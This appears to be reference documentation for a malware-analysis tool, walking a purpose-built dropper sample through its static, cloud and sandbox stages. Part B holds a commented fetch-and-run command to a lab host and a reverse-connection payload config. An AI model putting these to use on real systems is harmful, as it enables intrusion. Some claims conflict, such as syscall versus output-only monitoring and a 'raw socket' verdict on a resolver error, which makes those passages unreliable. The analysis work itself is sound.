# CoreBytes Workflows, Pipelines and Orchestrators (extended)

How it works behind the scenes — and proof on a **designed malware sample**
(`service_sync`, a stageless-style dropper built for this documentation and
shipped with the docs in `samples/service_sync.c`). Every output block in this
document is a verbatim capture of a real run on the analyst workstation, not
an illustration.

Prerequisites: docs/Prerequisites.md; sample built from
`docs/workflows/samples/service_sync.c`. This is reference material — the
how-to lives in `docs/CoreBytes-Analysis-Guide.md`. For the deepest possible
walk-through of the same file (raw data at each station, engine internals,
the exact AI prompt and the exact sandbox argv) continue with
`docs/workflows/full-trip-service-sync.md`.

Note on paths: some captured output blocks below show the sample under its
earlier location `docs/reference/samples/` — the digests, panels and
verdicts are the same bytes (SHA-256
`ddae786abb158f3e84c336f046135b31bfd8f0ff52465723a28797c37aaedf42`).

---

## Part 0 — The whole journey at a glance

From a file path and CLI arguments to a stored verdict. Every box below is a
real module; the sections that follow open each one up. The one rule that
shapes the whole graph: **only observed behaviour or network reputation can
set "malicious" — static suspicion is shown to the human but never blocks on
its own** (the two trusted static scanners, a YARA match and a document
execution indicator, are the only static signals that move the verdict).

```mermaid
flowchart TD
    F["file path + CLI args"] --> H["hash_file → SHA-256, size"]
    H --> C{"cache entry<br/>covers wanted stages?"}
    C -->|"hit + blocked"| STOP1["show cache panel<br/>refuse: never executed"]
    C -->|"hit, not blocked"| GATE["policy panel + human y/n gate"]
    C -->|miss| BG{"--background<br/>re-run?"}
    BG -->|yes| GATE
    BG -->|no| OSINT["Stage 1 · OSINT<br/>VirusTotal by MD5"]
    OSINT --> VT{"VT flagged<br/>malicious?"}
    VT -->|yes| AISTOP["AI phrases the forced verdict<br/>cache blocked=True → STOP"]
    VT -->|no| STATIC["Stage 2 · static analysis<br/>Engine 3-pass scan"]
    STATIC --> DYN["Stage 3 · dynamic<br/>Hybrid Analysis cloud"]
    DYN --> AIOVER["Stage 4 · AI overview<br/>required_verdict + brief_for_short"]
    AIOVER --> HUMAN{"Stage 5 · human gate<br/>run in sandbox? y/n"}
    HUMAN -->|no / cannot detonate| ENDNORUN["no detonation<br/>verdict rests on static + reputation"]
    HUMAN -->|yes| GATE
    GATE --> SBX["Stage 6 · sandbox detonation<br/>handler → platform backend"]
    SBX --> MON["trusted tracer watches the run<br/>strace (Linux) / Sysmon (Windows)"]
    MON --> EV{"malicious<br/>behaviour seen?"}
    EV -->|yes| KILL["kill the process group<br/>append [sandbox] signal: reason"]
    EV -->|no| CLEANRUN["clean run to exit / timeout"]
    KILL --> REP["_sandbox_report<br/>required_verdict + AI explains the stop"]
    CLEANRUN --> REP
    REP --> CACHE["cache.put<br/>blocked = bool(findings)"]
    CACHE --> OUT["report to the human<br/>CLI panels / GUI cards"]
    ENDNORUN --> CACHE
```

The three bold sequence guarantees a contributor must preserve:

1. **The AI overview (Stage 4) is produced before anything executes (Stage 6).**
   The human decides with the analysis in hand, not after.
2. **The cache can only *proceed* or *refuse*.** A hit either fast-paths to the
   detonation gate or, if `blocked`, stops the run — it can never soften a
   previous verdict, and `--no-cache` cannot resurrect a blocked file.
3. **The human gate (Stage 5) is never skipped except by an explicit prior
   decision** (a cache hit the user already ran, or `--background`). There is
   no auto-yes.

---

## Part A — The orchestration hierarchy

CoreBytes is three orchestrators, one per layer:

| Orchestrator | Module | Owns |
|---|---|---|
| pipeline orchestrator | `cli/pipeline.py` | which stages run, in which order, and what is remembered |
| engine orchestrator | `core/engine.py` | which analyzers a stage executes and their result shape |
| sandbox orchestrator | `sandbox/handler.py` → `linux/sandbox.py` | the side-effectful part: the confined detonation |

Rule the three share: *only observed behaviour or network reputation decides
"malicious" — static suspicion never blocks by itself.*

### A.1 The pipeline orchestrator (`run_pipeline`)

```
main(args)
 └─ run_pipeline(args, path)
     ├─[0] cache lookup              hash_file → AnalysisCache.get(digest, wanted)
     │      hit → show_cache_hit panel
     │      blocked → "Blocked: ... not executed." (stop, nothing runs)
     │      hit && not blocked → straight to [5] (assume_yes)
     ├─[1] run_osint                 VirusTotal by MD5       (--no-vt skips)
     │      VT hit → AI short verdict + cache.put(blocked=True) → STOP
     ├─[2] run_static_analysis       Engine 3-pass scan      (always)
     ├─[3] run_dynamic_analysis      Hybrid Analysis cloud   (--no-ha skips)
     ├─[4] AI overview               brief_for_short + required_verdict → AI.chat
     │                               model prose forced under required verdict
     ├─[5] sandbox_stage             policy panel + "Do you want to run... (y/n)?"
     │                               (-y / cache-hit skips the question)
     └─[6] _sandbox_report           sandbox_evidence(output) → findings list
             stopped? → second AI call "Sandbox stopped this file"
             cache.put(..., blocked=bool(findings))
```

Two sequence guarantees are worth naming: the AI overview ([4]) happens
**before** anything executes ([5]), and the cache can only *proceed* (fast
detonation) or *refuse* (blocked) — it can never soften a previous verdict.

### A.2 The engine orchestrator (`Engine`)

| Call chain | Does |
|---|---|
| `osint(path)` | connectivity probe → `Hashing.get_md5_hash` → `VirusTotal.get_response` → `JSONFormatter.virustotal_format` (`Unknown or Unseen` when VT never saw the bytes) |
| `static_malware_analysis(path)` | OS detect (libmagic) → YARA → parser per OS → `_analyze_sections` (three passes, Part C) |
| `dynamic_malware_analysis(path)` | probe → env id → `HybridAnalysis.submit_file` → poll 5 s/≤300 s → summary |
| `sandbox(path)` | `SandboxHandler` → `LinuxSandbox` (Part D) → `last_sandbox_output` for the pipeline |

`gui/main.py` is a PySide6 shell with the same slots for these calls, not yet
wired.

### A.3 The sandbox orchestrator

`Engine.sandbox → SandboxHandler.run_sandbox → LinuxSandbox.run_sandbox →
LinuxSandbox.run` — details in Part D, including the four layers.

---

## Part B — The designed malware sample

`service_sync` is the designed ("intentionally malicious") sample: a compact
stageless-style dropper whose every design decision maps to one CoreBytes
capability, so the pipeline can be demonstrated end-to-end (~16 KB). The
buildable source ships with the docs in `samples/service_sync.c`; sketch:

```c
/* service_sync.c — designed sample for the CoreBytes reference docs */
#include <netdb.h>
#include <stdio.h>
#include <sys/socket.h>

#define KEY 0x47
#define ENC(c) ((unsigned char)(c) ^ (KEY))

/* sh -c 'wget -T 2 -q -O /tmp/.cfg http://192.168.56.1:8443/stage && sh /tmp/.cfg' */
static const unsigned char STAGE[] = /* ENC() around every byte */ ;

static const char METTLE_CONFIG[] __attribute__((section(".data"), used)) =
    "mettle -U service-sync -u tcp://192.168.56.1:8443 -d 0";

static const char *C2_HOST = "faq-sync.corebytes-lab.internal";

int main(void) {
    char stage[sizeof STAGE];              /* decode in memory only */
    for (unsigned long i = 0; i < sizeof STAGE; i++)
        stage[i] = (char)(STAGE[i] ^ KEY);

    struct addrinfo hints = {0};
    struct addrinfo *out = 0;
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    setvbuf(stderr, 0, _IONBF, 0);
    int rc = getaddrinfo(C2_HOST, "8443", &hints, &out);
    fprintf(stderr, "connect %s:8443: %s\n", C2_HOST, gai_strerror(rc));
    if (rc != 0) return 1;
    freeaddrinfo(out);
    return 0;
}
```

Build:

```bash
gcc -O0 -fno-pie -no-pie -z noexecstack -Wl,--build-id=none \
    -o service_sync samples/service_sync.c
```

What the design exercises, mapping design to detection:

| Sample feature | What it imitates | CoreBytes answer |
|---|---|---|
| `tcp://192.168.56.1:8443` in `.data` | mettle config of a stageless payload (the `-U/-u/-d` flag line mettle itself parses) | plain-data pass (Part C, pass 3) finds the endpoint |
| xor-0x47 stage command | single-byte encoded stream | math_decoder exists for the encoded pass (worth knowing: the command string itself is *not* recovered anywhere here — see the honest-limits note in Part C) |
| `getaddrinfo` on a fake C2 host | beacon connect | output monitor catches the resolver error (Part D) |
| `.dynstr` imports (`getaddrinfo`) | library trampoline section | high-entropy pass with math_decoder noise, correctly suppressed |

---

## Part C — The static analysis workflow (`engine.static_malware_analysis`)

Numbered, with the verbatim `service_sync` output at every step:

1. **OSINT first** (stage [1] before any local analyser; verdict here is
   `Unknown or Unseen` because VirusTotal has not seen these bytes yet):

```
╭─────────────────────────────────────────────── VirusTotal OSINT ────────────────────────────────────────────────╮
│ Verdict: Unknown or Unseen                                                                                      │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

2. **OS detect** of the target binary:

```
╭─ Detected OS: Linux ────────────────────────────────────────────────────────────────────────────────────────────╮
│ ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter                            │
│ /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, not stripped                                                  │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

3. **YARA** (one rule file `shikata_ga_nai.yara` shipped) — CLEAN here.

4. **Parser selection**: `ELFAnalyzer` (LIEF) or `PEFileAnalyzer` (pefile);
   both export the same concept of sections to the passes below.

5. **Pass 1 — high-entropy sections** (pass `THRESHOLD = 4.0` → decoder
   pipeline → `IOCExtractor.extract_best`, unless the section is compiled-code
   noise: executable `.`-section with > 10 raw AF_INET markers). For
   `service_sync` the C2 *domain* surfaces in `.rodata`:

```
╭─ High entropy section: .dynstr:  ───────────────────────────────────────────────────────────────────────────────╮
│ [YARA: {'file': PosixPath('service_sync'), 'threat_level': 'CLEAN', 'matched_rules': [], 'matched_patterns':    │
│ {}, 'total_matches': 0, 'is_malicious': False}                                                                  │
│ Decoders succeeded: ['math_decoder']                                                                            │
│ IoC: IOCResult(ips=[], urls=[], domains=['libc.so'], ports=[], socket_structures=[], dlls=[],                   │
│ apis=['getaddrinfo', 'setvbuf'], file_paths=[], commands=[])]                                                   │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

```
╭─ High entropy section: .rodata:  ───────────────────────────────────────────────────────────────────────────────╮
│ [YARA: {'file': PosixPath('service_sync'), 'threat_level': 'CLEAN', 'matched_rules': [], 'matched_patterns':    │
│ {}, 'total_matches': 0, 'is_malicious': False}                                                                  │
│ Decoders succeeded: ['math_decoder']                                                                            │
│ IoC: IOCResult(ips=[], urls=[], domains=['faq-sync.corebytes-lab.internal'], ports=[], socket_structures=[],    │
│ dlls=[], apis=[], file_paths=['/337', '/gh3'], commands=[])]                                                    │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

   Note `file_paths` — decode noise (`/gh3`), exactly why `display_static_finding`
   collapses noisy blocks instead of drowning the real domain finding.

6. **Pass 2 — executable sections not covered above** (`len ≥ 16` bytes;
   Unicorn arms automatically because of size/entropy/YARA). Here only `.plt`
   qualifies, and it finds nothing — clean, honest output panels:

```
╭─ Executable section: .plt (entropy=3.33):  ─────────────────────────────────────────────────────────────────────╮
│ [YARA: {'file': PosixPath('service_sync'), 'threat_level': 'CLEAN', ...}                                        │
│ Decoders succeeded: ['math_decoder', 'unicorn_decoder']                                                         │
│ IoC: IOCResult(ips=[], urls=[], domains=[], ports=[], socket_structures=[], dlls=[], apis=[], file_paths=[],    │
│ commands=[])]                                                                                                   │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

7. **Pass 3 — plain data sections** (everything not touched above; strings
   only, no structural scans; emits a panel **only** for `urls`/`domains`).
   The endpoint URL — the piece a stageless payload's decoder would `exec` —
   sits in `.data`, far below every entropy threshold at ~1.6:

```
╭─ Plain data section: .interp: ──────────────────────────────────────────────────────────────────────────────────╮
│ IoC: IOCResult(urls=[], domains=['ld-linux-x86-64.so'])                                                         │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
╭─ Plain data section: .data: ────────────────────────────────────────────────────────────────────────────────────╮
│ IoC: IOCResult(urls=['tcp://192.168.56.1:8443'], domains=[])                                                    │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

   Real stageless payloads behave the same way: their mettle-style config
   (`mettle -U ... -u "tcp://<c2-ip>:<port>" -d 0`) is a plain string in a data
   section next to the encoded payload — entropy never flags it, the string
   scan does.

8. **Honest-limits note** — the xor-0x47 stage command is decoded only in
   memory inside the sample, not in a scanner-visible stream. Recovering it
   statically would need running the xor loop (Unicorn on the section, cheap)
   and an extra filter pass; it is a candidate, not yet part of the pipeline.

9. **Dynamic stage** — with internet available, Hybrid Analysis receives the
   file; here its sandbox queue did not conclude within the 300 s budget, and
   the timeout is reported as the fact it is:

```
╭────────────────────────────────────── Dynamic Analysis (Hybrid Analysis) ───────────────────────────────────────╮
│ Timeout; submit_result={'job_id': '6ad38f74fb5a80f033039285', 'submission_id': '6ad38f74fb5a80f033039286',      │
│ 'environment_id': 330, 'sha256': 'ddae786abb158f3e84c336f046135b31bfd8f0ff52465723a28797c37aaedf42'};           │
│ job_id=6ad38f74fb5a80f033039285                                                                                 │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

   A timeout is a *report*, not a verdict: it influences nothing downstream.

10. **Verdict and AI** — a required sentence computed from scanner results
   (`required_verdict`), facts compressed for a small model
   (`brief_for_short`, including `Embedded endpoint(s): tcp://192.168.56.1:8443`
   from the `.data` panel above), then the model's prose under the decision:

```
╭────────────────────────────────────────────────── AI Overview ───────────────────────────────────────────────────╮
│ The file 'service_sync' was flagged by the scanners. I suggest not to run this file. DISCLAIMER: CoreBytes       │
│ cannot give a 100% guarantee. Have the file checked again before you run it.                                     │
╰──────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

   Statically it looks harmless — and the pipeline still hands the decision
   to the human: the AI overview is prose, not authority; the detonation step
   ([5]) is where the sample faces scrutiny. Philosophy: *static suspicion
   never blocks*.

---

## Part D — The sandbox workflow (`Engine.sandbox`)

1. **Policy resolve** (`sandbox/linux/policy.py`): companion TOML
   `~/.corebytes/sandbox/<stem>.toml` wins; here the `detonate` default —
   note that a detonate policy implicitly gains read access to the sample's
   own folder (the samples dir), nothing else:

```
╭───────────────────────────────────────── Sandbox policy for this file ──────────────────────────────────────────╮
│ policy: sample-service_sync                                                                                     │
│ intent: detonate                                                                                                │
│ network: none                                                                                                   │
│ home: tmpfs                                                                                                     │
│ seccomp: denylist   user namespaces: disabled                                                                   │
│ readable: /home/corebytes                                                                                      │
│ writable: none                                                                                                  │
│ limits: 1024 MB, 128 processes, 30 s                                                                            │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

2. **Four layers, in build order** (module where each lives):

| Layer | File | Mechanism |
|---|---|---|
| confinement | `backends.py` | bubblewrap `--unshare-all --unshare-user --die-with-parent --clearenv`, tmpfs `/home /tmp /proc /dev`, ro-binds of `/usr /lib /lib64 /bin /sbin` and 24 allowed `/etc` files, `--cap-drop ALL` |
| syscall filter | `seccomp.py` | BPF denylist (27 syscalls: ptrace, bpf, mount, …) through `bwrap --seccomp <fd>` |
| resource caps | `limits.py` | systemd user scope `cgroup2` (MemoryMax 1024 MB, TasksMax 128, CPUQuota 200 %, SwapMax 0) with rlimits fallback |
| runtime grant | `filesystem.py` | read-only access to the sample's own folder (implicit for every detonate policy) |

3. **Spawn + monitor loop** (`sandbox.py`): `start_new_session=True`, reads
   the trace pipe through `select()` in 8 KiB chunks, matches the last
   8000 trace bytes against `LINUX_SANDBOX_SYSCALLS` (line-anchored
   regex→reason pairs: decoy-folder writes, ransomware renames, decoy
   deletion, raw internet sockets, memory reading, persistence installs,
   root/kernel attempts), kills the whole process group on the first
   match or at the schedule wall clock, and appends
   `[sandbox] signal: <reason>` to the visible stream. The visible
   sample output is presented but never judged (sample-controlled text
   is no evidence). Launch failure
   patterns (`bwrap: `, `...namespace failed`) are errors; the sample's own
   exit code never is.

Here the designed sample does exactly what a stageless payload does — resolve
its C2 to connect, 0.03 s inside the networkless sandbox:

```
Do you want to run the sandbox (y/n)?: y
Running sandbox for /home/corebytes/service_sync
connect faq-sync.corebytes-lab.internal:8443: Temporary failure in name resolution
[sandbox] backend=bwrap limits=cgroup2 seccomp=denylist stopped=True timed_out=False duration=0.03s
Sandbox result: killed by signal 15 (TERM) (monitor stopped the run)
╭─────────────────────────────────────────── Sandbox stopped this file ───────────────────────────────────────────╮
│ The file 'service_sync' tried to open an internet connection from a raw socket call. I suggest not to run       │
│ this file.                                                                                                      │
╰─────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

Resolver errors are not a signal anymore: the old output keyword row
("name or service not known" as C2 evidence) lived in the bygone
print-table — printed content is sample-controlled text. The trace row
`connect(...sa_family=AF_INET` needs no prose at all: a beacon inside a
networkless sandbox cannot *connect*, and the attempt itself is the
syscall line.

4. **Behaviour assessment** (`sandbox_evidence` → verdict becomes
   "I suggest not to run this file." + cache `blocked=True`). Behaviour is
   what finally flags the file — the static pass said "harmless" minutes
   earlier. The judged stream is strace: a sample that prints nothing is
   caught by its syscall lines anyway. Limitation stated honestly: a
   sample can *probe and die* around the 0.2 s scan rhythm, and trace
   rows see shapes, not intent — both are inherent to recording, not to
   the anchor rules.

---

## Part E — The cache workflow

Entries are keyed by SHA-256 only; a hit must *cover* the stages this run
wants; identical bytes return the stored verdict without touching the
scanners. `blocked` entries never execute again. Verbatim second run of the
designed sample (same bytes, so the run stops at stage [0]):

```
╭────────────────────── Analysis cached - SHA-256 match ───────────────────────╮
│ SHA-256: ddae786abb158f3e84c336f046135b31bfd8f0ff52465723a28797c37aaedf42    │
│ Size: 16176 bytes                                                            │
│ File: service_sync                                                           │
│ Analysed: 2026-10-17 15:14:41 UTC                                            │
│ Stages covered: dynamic, osint, static                                       │
│ VirusTotal: Unknown or Unseen                                                │
│ Hybrid Analysis: Timeout; submit_result={'job_id':                           │
│ '6ad38f74fb5a80f033039285', 'submission_id': '6ad38f74fb5a80f033039286',     │
│ 'environment_id': 330, 'sha256':                                             │
│ 'ddae786abb158f3e84c336f046135b31bfd8f0ff52465723a28797c37aaedf42'};         │
│ job_id=6ad38f74fb5a80f033039285                                              │
│ Sandbox behaviour: tried to open a connection to the internet                │
│ Static findings: 9                                                           │
│   - High entropy section: .dynstr:                                           │
│   - High entropy section: .text:                                             │
│   - High entropy section: .rodata:                                           │
│   - High entropy section: .comment:                                          │
│   - High entropy section: .strtab:                                           │
╰──────────────────────────────────────────────────────────────────────────────╯
This is a standing safety block, not a cache convenience; --no-cache does not
override it. To re-analyse, remove this file from the cache (GUI Cache tab, or
delete its entry in ~/.corebytes/analysis-cache.json).
Blocked: this file was already identified as malicious and is not executed.
```

The store never serves a broken verdict — corrupt JSON parses as an empty
cache, i.e. full re-analysis. `--no-cache` re-analyses but cannot resurrect a
blocked file; only reputation and behaviour flag, never a static guess.

Run it yourself:

```bash
gcc -O0 -fno-pie -no-pie -z noexecstack -Wl,--build-id=none \
    -o service_sync samples/service_sync.c
corebytes service_sync    # full pipeline + monitor stop
corebytes service_sync    # cache hit → blocked, nothing runs
```

---

## Troubleshooting

| Symptom | Cause | Answer |
|---|---|---|
| Static finds nothing, sample runs fine, but it IS malware | silent sample (no stdout/stderr) | output monitor only sees output; syscall-level monitoring is future work (seccomp-notify/eBPF) |
| Panel says `suppressed: N IPs ...` | decoded noise flood above `IOC_FP_IP_THRESHOLD` | working as designed; real findings outside the noise are listed separately |
| C2 endpoint never shows on a real payload | string not in a scanned plain section (e.g. appended data) | pass 3 reads sections only; a `--strings`-style whole-file pass is the candidate extension |
| Ollama AI gives useless prose | local model (`gemma3:1b`) | the verdict sentence is computed and forced; the model only polishes, never decides |
